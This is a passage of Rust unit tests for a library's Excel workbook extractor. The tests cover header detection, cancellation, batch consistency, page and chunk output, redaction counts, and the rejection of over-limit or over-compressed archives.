                "[Content_Types].xml".to_owned(),
                r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>"#.to_owned(),
            ),
            (
                "_rels/.rels".to_owned(),
                format!(r#"<Relationships xmlns="{RELS}"><Relationship Id="rId1" Type="{TYPES}/officeDocument" Target="xl/workbook.xml"/></Relationships>"#),
            ),
        ];
        let mut workbook_sheets = String::new();
        let mut workbook_rels = String::new();
        for (index, (name, rows, table)) in sheets.iter().enumerate() {
            let number = index + 1;
            workbook_sheets.push_str(&format!(
                r#"<sheet name="{name}" sheetId="{number}" r:id="rId{number}"/>"#
            ));
            workbook_rels.push_str(&format!(
                r#"<Relationship Id="rId{number}" Type="{TYPES}/worksheet" Target="worksheets/sheet{number}.xml"/>"#
            ));
            let table_parts = match table {
                Some(table) => {
                    parts.push((
                        format!("xl/worksheets/_rels/sheet{number}.xml.rels"),
                        format!(
                            r#"<Relationships xmlns="{RELS}"><Relationship Id="rId1" Type="{TYPES}/table" Target="../tables/table{number}.xml"/></Relationships>"#
                        ),
                    ));
                    parts.push((format!("xl/tables/table{number}.xml"), table.clone()));
                    r#"<tableParts count="1"><tablePart r:id="rId1"/></tableParts>"#
                }
                None => "",
            };
            parts.push((
                format!("xl/worksheets/sheet{number}.xml"),
                format!(r#"<worksheet xmlns="{MAIN}" xmlns:r="{TYPES}"><sheetData>{rows}</sheetData>{table_parts}</worksheet>"#),
            ));
        }
        parts.push((
            "xl/workbook.xml".to_owned(),
            format!(r#"<workbook xmlns="{MAIN}" xmlns:r="{TYPES}"><sheets>{workbook_sheets}</sheets></workbook>"#),
        ));
        parts.push((
            "xl/_rels/workbook.xml.rels".to_owned(),
            format!(r#"<Relationships xmlns="{RELS}">{workbook_rels}</Relationships>"#),
        ));

        let mut buffer = Vec::new();
        {
            let mut zip = zip::ZipWriter::new(Cursor::new(&mut buffer));
            for (name, data) in &parts {
                zip.start_file(name.as_str(), SimpleFileOptions::default()).unwrap();
                zip.write_all(data.as_bytes()).unwrap();
            }
            zip.finish().unwrap();
        }
        buffer
    }

    /// An Excel table part over `range` naming the columns `names`, with `attributes` on `<table>`.
    #[cfg(feature = "excel")]
    fn table_part(range: &str, names: [&str; 2], attributes: &str) -> String {
        let [first, second] = names;
        format!(
            r#"<table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" id="1" name="T" displayName="T" ref="{range}"{attributes}><autoFilter ref="{range}"/><tableColumns count="2"><tableColumn id="1" name="{first}"/><tableColumn id="2" name="{second}"/></tableColumns></table>"#
        )
    }

    #[cfg(feature = "excel")]
    fn inline_row(number: u32, cells: [&str; 2]) -> String {
        let [a, b] = cells;
        format!(
            r#"<row r="{number}"><c r="A{number}" t="inlineStr"><is><t>{a}</t></is></c><c r="B{number}" t="inlineStr"><is><t>{b}</t></is></c></row>"#
        )
    }

    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn excel_table_header_row_declares_the_header_row() {
        let header_then_data = format!("{}{}", inline_row(1, ["Name", "Ort"]), inline_row(2, ["Anna", "Bonn"]));
        let data_only = format!("{}{}", inline_row(1, ["Anna", "Bonn"]), inline_row(2, ["Ben", "Kiel"]));
        let labels_above_table = format!(
            "{}{}{}",
            inline_row(1, ["Name", "Ort"]),
            inline_row(5, ["Name", "Ort"]),
            inline_row(6, ["Anna", "Bonn"])
        );
        let data = build_table_part_xlsx(&[
            (
                "Liste",
                &header_then_data,
                Some(table_part("A1:B2", ["Name", "Ort"], r#" headerRowCount="1""#)),
            ),
            ("Plain", &header_then_data, None),
            (
                "NoHeader",
                &data_only,
                Some(table_part("A1:B2", ["Anna", "Bonn"], r#" headerRowCount="0""#)),
            ),
            (
                "Labels",
                &labels_above_table,
                Some(table_part("A5:B6", ["Name", "Ort"], "")),
            ),
        ]);
        let config = ExtractionConfig {
            include_document_structure: true,
            max_archive_depth: 0,
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..Default::default()
        };
        let extractor = ExcelExtractor::new();
        let header = Some(vec!["Name".to_string(), "Ort".to_string()]);

        // `.xltx` is read by path through the generic reader, not the XLSX-family one, and
        // must declare the same header rows as the bytes.
        for (suffix, mime) in [
            (
                ".xlsx",
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            ),
            (
                ".xltx",
                "application/vnd.openxmlformats-officedocument.spreadsheetml.template",
            ),
        ] {
            let path = tempfile::Builder::new().suffix(suffix).tempfile().unwrap();
            std::fs::write(path.path(), &data).unwrap();
            for doc in [
                extractor.extract_content(&data, mime, &config).await.unwrap(),
                extractor.extract_path(path.path(), mime, &config).await.unwrap(),
            ] {
                let result = crate::extraction::derive::derive_extraction_result(
                    doc,
                    true,
                    crate::core::config::OutputFormat::Plain,
                );
                assert_eq!(
                    result
                        .tables
                        .iter()
                        .map(|table| table.columns.clone())
                        .collect::<Vec<_>>(),
                    [header.clone(), None, None, None],
                    "{suffix}"
                );
                let pages = result.pages.as_ref().expect("Excel always has pages");
                assert_eq!(
                    pages
                        .iter()
                        .map(|page| page.tables[0].columns.clone())
                        .collect::<Vec<_>>(),
                    [header.clone(), None, None, None],
                    "{suffix}"
                );
                let header_cells: Vec<usize> = result
                    .document
                    .expect("document structure")
                    .nodes
                    .into_iter()
                    .filter_map(|node| match node.content {
                        crate::types::NodeContent::Table { grid } => {
                            Some(grid.cells.iter().filter(|cell| cell.is_header).count())
                        }
                        _ => None,
                    })
                    .collect();
                assert_eq!(header_cells, [2, 0, 0, 0], "{suffix}");
            }
        }
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[tokio::test]
    async fn cancelled_excel_worker_does_not_call_the_parser() {
        let (started_tx, started_rx) = std::sync::mpsc::channel();
        let cancel = crate::cancellation::CancellationToken::new();
        cancel.cancel();
        let data = build_test_xlsx(&[]);
        let result = crate::core::runtime::run_blocking(&tokio::runtime::Handle::current(), Some(&cancel), move |_| {
            started_tx.send(()).unwrap();
            read_excel_bytes(&data, ".xlsx", &Default::default())
        })
        .await;
        assert!(matches!(result, Err(crate::XbergError::Cancelled)));
        assert_eq!(started_rx.try_recv(), Err(std::sync::mpsc::TryRecvError::Disconnected));
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[tokio::test]
    async fn excel_parse_stops_at_the_next_sheet_once_the_token_is_cancelled() {
        let cancel = crate::cancellation::CancellationToken::new();
        let data = build_test_xlsx(&[]);
        let worker_cancel = cancel.clone();
        let (outcome_tx, outcome_rx) = std::sync::mpsc::channel();
        let result = run_excel_read(&tokio::runtime::Handle::current(), Some(&cancel), move || {
            worker_cancel.cancel();
            let outcome = read_excel_bytes(&data, ".xlsx", &Default::default());
            outcome_tx
                .send(matches!(outcome, Err(crate::XbergError::Cancelled)))
                .unwrap();
            outcome
        })
        .await;
        assert!(matches!(result, Err(crate::XbergError::Cancelled)));
        assert!(outcome_rx.recv().unwrap(), "the parse itself must observe the cancel");
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn single_and_batch_excel_outputs_match_for_bytes_and_paths() {
        crate::core::runtime::global_runtime().unwrap().block_on(async {
            let data = build_test_xlsx(&[]);
            let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
            std::fs::write(path.path(), &data).unwrap();
            let config = ExtractionConfig {
                include_document_structure: true,
                ..Default::default()
            };
            let extractor = ExcelExtractor::new();
            let make_json = |doc| serde_json::to_value(doc).unwrap();

            let bytes = || extractor.extract_content(&data, XLSX_MIME, &config);
            let file = || extractor.extract_path(path.path(), XLSX_MIME, &config);
            let single_content = make_json(bytes().await.unwrap());
            let single_path = make_json(file().await.unwrap());
            assert_eq!(
                single_content,
                make_json(crate::core::batch_mode::with_batch_mode(bytes()).await.unwrap())
            );
            assert_eq!(
                single_path,
                make_json(crate::core::batch_mode::with_batch_mode(file()).await.unwrap())
            );

            let inputs = vec![
                crate::ExtractInput::from_uri(path.path().to_str().unwrap()),
                crate::ExtractInput::from_bytes(data.clone(), XLSX_MIME, None),
            ];
            let config = ExtractionConfig {
                use_cache: false,
                max_archive_depth: 0,
                ..config
            };
            let batch = crate::extract_batch(inputs.clone(), &config).await.unwrap();
            assert_eq!(batch.results.len(), inputs.len());
            for (input, from_batch) in inputs.into_iter().zip(batch.results) {
                let single = crate::extract(input, &config).await.unwrap();
                assert_eq!(single.results.len(), 1);
                let from_single = &single.results[0];
                assert_eq!(from_batch.content, from_single.content);
                assert_eq!(from_batch.document, from_single.document);
                assert_eq!(from_batch.mime_type, XLSX_MIME);
                assert!(from_batch.content.contains("Hello"));
            }
        });
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn excel_reads_inline_without_a_tokio_runtime() {
        let data = build_test_xlsx(&[]);
        let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(path.path(), &data).unwrap();
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            output_format: crate::core::config::OutputFormat::Plain,
            ..Default::default()
        };
        for result in [
            futures::executor::block_on(extractor.extract_content(&data, XLSX_MIME, &config)),
            futures::executor::block_on(extractor.extract_path(path.path(), XLSX_MIME, &config)),
        ] {
            let pages = result.unwrap().prebuilt_pages.unwrap();
            assert_eq!(pages.len(), 1);
            assert!(pages[0].content.contains("Hello"), "{:?}", pages[0].content);
        }
    }

    /// GH#642: the archive entry-count ceiling for XLSX must come from
    /// `config.security_limits.max_files_in_archive`, the same as the DOCX/PPTX top-level
    /// containers, not be silently unenforced. This uses a limit (3) well below the base
    /// 5-entry archive, so the unfixed code (no entry-count check at all in
    /// `read_excel_bytes`) always extracts successfully here, while the fixed code rejects it.
    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn single_excel_read_resumes_the_worker_panic() {
        let panic = std::panic::catch_unwind(|| {
            let runtime = crate::core::runtime::global_runtime().unwrap();
            runtime.block_on(run_excel_read(runtime.handle(), None, || -> Result<()> {
                panic!("single workbook worker panic")
            }))
        })
        .expect_err("the worker panic must reach the single caller");
        assert_eq!(
            panic.downcast_ref::<&str>().copied(),
            Some("single workbook worker panic")
        );
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn pre_cancelled_excel_path_returns_cancellation_inline() {
        let valid_workbook = build_test_xlsx(&[]);
        let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(path.path(), valid_workbook).unwrap();

        let extractor = ExcelExtractor::new();
        let token = crate::cancellation::CancellationToken::new();
        token.cancel();
        let config = ExtractionConfig {
            runtime: crate::core::config::ExtractionRuntime::with_token(token),
            max_archive_depth: 0,
            ..Default::default()
        };
        let read = || extractor.extract_path(path.path(), XLSX_MIME, &config);
        let foreign_runtime = tokio::runtime::Builder::new_current_thread().build().unwrap();
        for result in [futures::executor::block_on(read()), foreign_runtime.block_on(read())] {
            assert!(matches!(result, Err(crate::XbergError::Cancelled)));
        }
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn pre_cancelled_excel_bytes_return_cancellation_before_parsing() {
        let extractor = ExcelExtractor::new();
        let token = crate::cancellation::CancellationToken::new();
        token.cancel();
        let config = ExtractionConfig {
            runtime: crate::core::config::ExtractionRuntime::with_token(token),
            max_archive_depth: 0,
            ..Default::default()
        };
        let read = || extractor.extract_content(b"not a workbook", XLSX_MIME, &config);
        let foreign_runtime = tokio::runtime::Builder::new_current_thread().build().unwrap();
        for result in [futures::executor::block_on(read()), foreign_runtime.block_on(read())] {
            assert!(matches!(result, Err(crate::XbergError::Cancelled)));
        }
    }

    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_honours_configured_archive_entry_limit() {
        let data = build_test_xlsx(&[]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            security_limits: Some(crate::extractors::security::SecurityLimits {
                max_files_in_archive: 3,
                ..Default::default()
            }),
            ..Default::default()
        };

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        assert!(
            result.is_err(),
            "an XLSX archive with more entries than the configured max_files_in_archive must be rejected"
        );
        let err_msg = result.unwrap_err().to_string();
        assert!(
            err_msg.contains('3'),
            "error should mention the configured limit (3), got: {}",
            err_msg
        );
    }

    /// Sibling of the rejection test above: the same archive shape, but under a configured
    /// limit that comfortably fits it, must still extract successfully.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_succeeds_under_configured_archive_entry_limit() {
        let data = build_test_xlsx(&[]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            security_limits: Some(crate::extractors::security::SecurityLimits {
                max_files_in_archive: 50,
                ..Default::default()
            }),
            ..Default::default()
        };

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        assert!(
            result.is_ok(),
            "an XLSX archive within the configured max_files_in_archive must extract successfully: {:?}",
            result.err()
        );
    }

    /// A normal workbook with no `security_limits` override (the common case) must still
    /// extract successfully under the default `SecurityLimits::max_files_in_archive`.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_succeeds_under_default_archive_entry_limit() {
        let data = build_test_xlsx(&[]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig::default();

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        assert!(
            result.is_ok(),
            "a normal workbook must extract successfully under the default archive entry limit: {:?}",
            result.err()
        );
    }

    /// GH#3416: a chart drawing of a few MiB deflating past the default ratio, in a
    /// workbook far too small to exhaust memory, must not reject the workbook.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_accepts_highly_compressible_media_below_ratio_floor() {
        let drawing = vec![b'A'; 2 * 1024 * 1024];
        let data = build_test_xlsx(&[("xl/media/image1.emf", &drawing)]);

        let result = ExcelExtractor::new()
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &ExtractionConfig::default(),
            )
            .await;

        assert!(
            result.is_ok(),
            "a 2 MiB media member must not reject the workbook: {:?}",
            result.err()
        );
    }

    /// Gap: XLSX had only an entry-count check (`check_zip_entry_count`, now
    /// `validate_zip_container`'s first half) -- no `ZipBombValidator`, so nothing
    /// ever checked aggregate declared uncompressed size or compression ratio.
    /// `ZipBombValidator` was previously uncallable from this file at all: its cfg
    /// gate (`archives`/`hwpx`/`iwork`/`office`) did not include `excel`. Against
    /// unfixed code this test fails: a highly compressible extra member sails
    /// through regardless of `max_compression_ratio`.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_rejects_high_compression_ratio_archive() {
        // 32 MiB of a single repeated byte, deflated: the smallest member the ratio
        // cap applies to (GH#3416), compressed far past the lowered limit.
        let bomb_payload = vec![0u8; 32 * 1024 * 1024];
        let data = build_test_xlsx(&[("xl/media/bomb.bin", &bomb_payload)]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            security_limits: Some(crate::extractors::security::SecurityLimits {
                max_compression_ratio: 5,
                ..Default::default()
            }),
            ..Default::default()
        };

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        let err = result.expect_err("a highly compressible member must be rejected under a low ratio limit");
        assert!(
            matches!(err, crate::error::XbergError::Security { .. }),
            "expected XbergError::Security, got: {err:?}"
        );
        assert!(
            err.to_string().to_lowercase().contains("ratio") || err.to_string().contains("ZIP bomb"),
            "error should name the ratio violation, got: {err}"
        );
    }

    /// Sibling of the ratio test above, bounding aggregate declared uncompressed size
    /// instead. Against unfixed code this also fails: no `max_archive_size` check
    /// existed for XLSX at all.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_rejects_archive_exceeding_max_size() {
        // Pseudo-random via a simple LCG so the entry's declared uncompressed size is
        // what trips the limit, not the ratio check.
        let mut state: u32 = 0x1234_5678;
        let payload: Vec<u8> = (0..8192)
            .map(|_| {
                state = state.wrapping_mul(1_103_515_245).wrapping_add(12_345);
                (state >> 16) as u8
            })
            .collect();
        let data = build_test_xlsx(&[("xl/media/big.bin", &payload)]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            security_limits: Some(crate::extractors::security::SecurityLimits {
                max_archive_size: 1024,
                max_compression_ratio: usize::MAX,
                ..Default::default()
            }),
            ..Default::default()
        };

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        let err = result.expect_err("an archive declaring more bytes than max_archive_size must be rejected");
        assert!(
            matches!(err, crate::error::XbergError::Security { .. }),
            "expected XbergError::Security, got: {err:?}"
        );
    }

    /// Positive control for both tests above: a validator that rejects everything
    /// would pass the negative tests too, so this proves an ordinary workbook's exact
    /// cell text still extracts under the default `SecurityLimits`.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_positive_control_exact_text_under_default_limits() {
        let data = build_test_xlsx(&[]);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            output_format: crate::core::config::OutputFormat::Plain,
            ..Default::default()
        };

        let doc = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await
            .expect("an ordinary workbook must extract under the default security limits");

        let pages = doc
            .prebuilt_pages
            .expect("workbook extraction always builds prebuilt pages");
        assert!(
            pages.iter().any(|p| p.content.contains("Hello")),
            "extracted content must contain the source cell's exact text, got: {:?}",
            pages
        );
    }

    /// With no `security_limits` override the container must still enforce the default
    /// `SecurityLimits::max_files_in_archive`: "unset" means the default ceiling, not "no
    /// ceiling". An archive past that default must be rejected.
    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_xlsx_extract_content_rejects_archive_over_default_entry_limit() {
        let default_limit = crate::extractors::security::SecurityLimits::default().max_files_in_archive;
        // `build_test_xlsx` writes five fixed parts of its own, so this alone already
        // exceeds the ceiling. Rebased onto the current helper, which takes the extra
        // parts as a slice rather than a count.
        let names: Vec<String> = (0..=default_limit).map(|i| format!("xl/extra_{i}.xml")).collect();
        let extra_parts: Vec<(&str, &[u8])> = names.iter().map(|n| (n.as_str(), b"<x/>".as_slice())).collect();
        let data = build_test_xlsx(&extra_parts);
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig::default();
        assert!(
            config.security_limits.is_none(),
            "this test must exercise the unset fallback, not an explicit limit"
        );

        let result = extractor
            .extract_content(
                &data,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await;

        assert!(
            result.is_err(),
            "an archive over the default max_files_in_archive must be rejected when no limit is configured"
        );
        let err_msg = result.unwrap_err().to_string();
        assert!(
            err_msg.contains(&default_limit.to_string()),
            "error should mention the default limit ({default_limit}), got: {err_msg}"
        );
    }

    #[test]
    fn test_without_page_tables_the_grid_moves_into_the_document() {
        let cells = vec![vec!["Name".to_string()], vec!["Alice".to_string()]];
        let grid = cells.as_ptr();
        let workbook = ExcelWorkbook {
            sheets: vec![ExcelSheet {
                name: "People".to_string(),
                markdown: "| Name |\n| --- |\n| Alice |\n".to_string(),
                row_count: 2,
                col_count: 1,
                cell_count: 2,
                table_cells: Some(cells),
            }],
            metadata: HashMap::new(),
            revisions: None,
        };

        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), false, true);

        assert_eq!(doc.tables[0].cells.as_ptr(), grid, "the sheet grid must not be copied");
        let pages = doc.prebuilt_pages.unwrap();
        assert!(pages[0].tables.is_empty());
        assert_eq!(pages[0].content, "## People\n\n| Name |\n| --- |\n| Alice |\n");
    }

    #[test]
    fn test_page_text_is_dropped_when_nothing_reads_it() {
        use crate::core::config::OutputFormat;
        let page = |config: &ExtractionConfig| needs_page_text(config);
        assert!(
            !page(&ExtractionConfig::default()),
            "markdown output re-renders every page"
        );
        for format in [OutputFormat::Plain, OutputFormat::Json] {
            let config = ExtractionConfig {
                output_format: format,
                ..Default::default()
            };
            assert!(page(&config), "plain/json output keeps the extractor's page text");
        }
        let requested = ExtractionConfig {
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..Default::default()
        };
        assert!(page(&requested));

        let workbook = ExcelWorkbook {
            sheets: vec![ExcelSheet {
                name: "People".to_string(),
                markdown: "| Name |\n| --- |\n| Alice |\n".to_string(),
                row_count: 2,
                col_count: 1,
                cell_count: 2,
                table_cells: Some(vec![vec!["Name".to_string()], vec!["Alice".to_string()]]),
            }],
            metadata: HashMap::new(),
            revisions: None,
        };
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), false, false);
        let pages = doc.prebuilt_pages.unwrap();
        assert!(pages[0].content.is_empty());
        assert_eq!(pages[0].is_blank, Some(false));
        assert_eq!(pages[0].sheet_name.as_deref(), Some("People"));
    }

    #[cfg(all(feature = "excel", feature = "redaction"))]
    #[tokio::test]
    async fn test_redaction_counts_findings_on_page_tables_that_are_not_returned() {
        let data = build_test_xlsx(&[]);
        let redacting = ExtractionConfig {
            use_cache: false,
            redaction: Some(crate::core::config::redaction::RedactionConfig {
                custom_terms: vec![crate::core::config::redaction::RedactionTerm::literal("Hello")],
                ..Default::default()
            }),
            ..Default::default()
        };
        let with_pages = ExtractionConfig {
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..redacting.clone()
        };

        let mut counts = Vec::new();
        for config in [redacting, with_pages] {
            let input = crate::ExtractInput::from_bytes(data.clone(), XLSX_MIME, None);
            let output = crate::extract(input, &config).await.unwrap();
            counts.push(output.results[0].redaction_report.as_ref().unwrap().total_redacted);
        }

        assert!(counts[0] > 0);
        assert_eq!(
            counts[0], counts[1],
            "dropping the pages must not change the audit count"
        );
    }

    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_page_tables_are_built_only_when_pages_are_requested() {
        let data = build_test_xlsx(&[]);
        let requested = ExtractionConfig {
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..Default::default()
        };

        for (config, page_tables) in [(ExtractionConfig::default(), 0), (requested, 1)] {
            let doc = ExcelExtractor::new()
                .extract_content(&data, XLSX_MIME, &config)
                .await
                .unwrap();

            assert_eq!(doc.tables.len(), 1);
            assert_eq!(doc.prebuilt_pages.unwrap()[0].tables.len(), page_tables);
        }
    }

    #[cfg(all(feature = "excel", feature = "chunking"))]
    #[tokio::test]
    async fn test_markdown_output_with_chunking_keeps_page_text_and_ranges() {
        let data = build_test_xlsx(&[]);
        let config = ExtractionConfig {
            use_cache: false,
            output_format: crate::core::config::OutputFormat::Markdown,
            chunking: Some(crate::core::config::ChunkingConfig::default()),
            ..Default::default()
        };

        let input = crate::ExtractInput::from_bytes(data, XLSX_MIME, None);
        let output = crate::extract(input, &config).await.unwrap();
        let document = &output.results[0];

        assert!(document.content.contains("Hello"), "{}", document.content);
        let pages = document.pages.as_ref().expect("chunking implies per-page output");
        assert_eq!(pages.len(), 1);
        assert!(pages[0].content.contains("Hello"), "{:?}", pages[0].content);
        let chunks = document.chunks.as_ref().expect("chunks");
        assert!(!chunks.is_empty());
        for chunk in chunks {
            assert!(chunk.content.contains("Hello"));
            assert_eq!(chunk.metadata.first_page, Some(1));
            assert_eq!(chunk.metadata.last_page, Some(1));
            assert!(chunk.metadata.byte_end <= document.content.len());
        }
    }

    #[cfg(all(feature = "excel", feature = "chunking"))]
    fn build_multi_sheet_xlsx() -> Vec<u8> {
        use std::io::{Cursor, Write};
        use zip::write::SimpleFileOptions;
        let sheets = [
            (
                "Data",
                r#"<row r="1"><c r="A1" t="inlineStr"><is><t>Name</t></is></c><c r="B1" t="inlineStr"><is><t>Qty</t></is></c></row><row r="2"><c r="A2" t="inlineStr"><is><t>Apple</t></is></c><c r="B2"><v>3</v></c></row>"#,
            ),
            ("Empty", ""),
            (
                "Q&amp;A_[x]",
                r#"<row r="1"><c r="A1" t="inlineStr"><is><t>Why</t></is></c></row><row r="2"><c r="A2" t="inlineStr"><is><t>Because</t></is></c></row>"#,
            ),
            (
                "Blank",
                r#"<row r="1"><c r="A1" t="inlineStr"><is><t></t></is></c></row>"#,
            ),
        ];
        let mut buffer = Vec::new();
        {
            let mut zip = zip::ZipWriter::new(Cursor::new(&mut buffer));
            let options = SimpleFileOptions::default();
            let mut types = String::from(
                r#"<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>"#,
            );
            let mut sheet_list = String::new();
            let mut rels = String::from(
                r#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
            );
            for (index, (name, _)) in sheets.iter().enumerate() {
                let n = index + 1;
                types.push_str(&format!(r#"<Override PartName="/xl/worksheets/sheet{n}.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>"#));
                sheet_list.push_str(&format!(r#"<sheet name="{name}" sheetId="{n}" r:id="rId{n}"/>"#));
                rels.push_str(&format!(r#"<Relationship Id="rId{n}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{n}.xml"/>"#));
            }
            types.push_str("</Types>");
            rels.push_str("</Relationships>");
            zip.start_file("[Content_Types].xml", options).unwrap();
            zip.write_all(types.as_bytes()).unwrap();
            zip.start_file("_rels/.rels", options).unwrap();
            zip.write_all(br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#).unwrap();
            zip.start_file("xl/workbook.xml", options).unwrap();
            zip.write_all(format!(r#"<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets>{sheet_list}</sheets></workbook>"#).as_bytes()).unwrap();
            zip.start_file("xl/_rels/workbook.xml.rels", options).unwrap();
            zip.write_all(rels.as_bytes()).unwrap();
            for (index, (_, rows)) in sheets.iter().enumerate() {
                zip.start_file(format!("xl/worksheets/sheet{}.xml", index + 1), options)
                    .unwrap();
                zip.write_all(format!(r#"<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>{rows}</sheetData></worksheet>"#).as_bytes()).unwrap();
            }
            zip.finish().unwrap();
        }
        buffer
    }

    /// Dropping the sheet text when nothing reads it must not change what a multi-sheet workbook
    /// returns: every sheet, the empty and blank ones included, keeps its page text and chunk pages.
    #[cfg(all(feature = "excel", feature = "chunking"))]
    #[tokio::test]
    async fn test_every_sheet_keeps_its_page_text_in_every_markup_output() {
        use crate::core::config::OutputFormat;
        let data = build_multi_sheet_xlsx();
        for format in [
            OutputFormat::Markdown,
            OutputFormat::Djot,
            OutputFormat::Html,
            OutputFormat::DocTags,
        ] {
            for chunked in [false, true] {
                let config = ExtractionConfig {
                    use_cache: false,
                    output_format: format.clone(),
                    pages: Some(crate::core::config::PageConfig {
                        extract_pages: true,
                        ..Default::default()
                    }),
                    chunking: chunked.then(|| crate::core::config::ChunkingConfig {
                        max_size: 40,
                        overlap: 5,
                        ..Default::default()
                    }),
                    ..Default::default()
                };
                let input = crate::ExtractInput::from_bytes(data.clone(), XLSX_MIME, None);
                let output = crate::extract(input, &config).await.unwrap();
                let document = &output.results[0];
                let pages = document.pages.as_ref().unwrap();
                let names: Vec<_> = pages.iter().map(|page| page.sheet_name.as_deref().unwrap()).collect();
                assert_eq!(names, ["Data", "Empty", "Q&A_[x]", "Blank"], "{format:?}");
                for page in pages {
                    assert!(
                        !page.content.is_empty(),
                        "{format:?} page {} lost its text",
                        page.page_number
                    );
                }
                assert!(pages[0].content.contains("Apple"), "{format:?}: {:?}", pages[0].content);
                assert!(pages[1].content.contains("Empty"), "{format:?}: {:?}", pages[1].content);
                assert!(
                    pages[2].content.contains("Because"),
                    "{format:?}: {:?}",
                    pages[2].content
                );
                if chunked {
                    let chunks = document.chunks.as_ref().unwrap();
                    assert!(
                        chunks.iter().any(|chunk| chunk.metadata.first_page == Some(3)),
                        "{format:?}: no chunk on the third sheet"
                    );
                }
            }
        }
    }

    #[cfg(feature = "excel")]
    #[tokio::test]
    async fn test_markdown_output_with_extract_pages_returns_page_content() {
        let data = build_test_xlsx(&[]);
        let config = ExtractionConfig {
            use_cache: false,
            output_format: crate::core::config::OutputFormat::Markdown,
            pages: Some(crate::core::config::PageConfig {
                extract_pages: true,
                ..Default::default()
            }),
            ..Default::default()
        };

        let input = crate::ExtractInput::from_bytes(data, XLSX_MIME, None);
        let output = crate::extract(input, &config).await.unwrap();
        let pages = output.results[0].pages.as_ref().expect("pages requested");

        assert_eq!(pages.len(), 1);
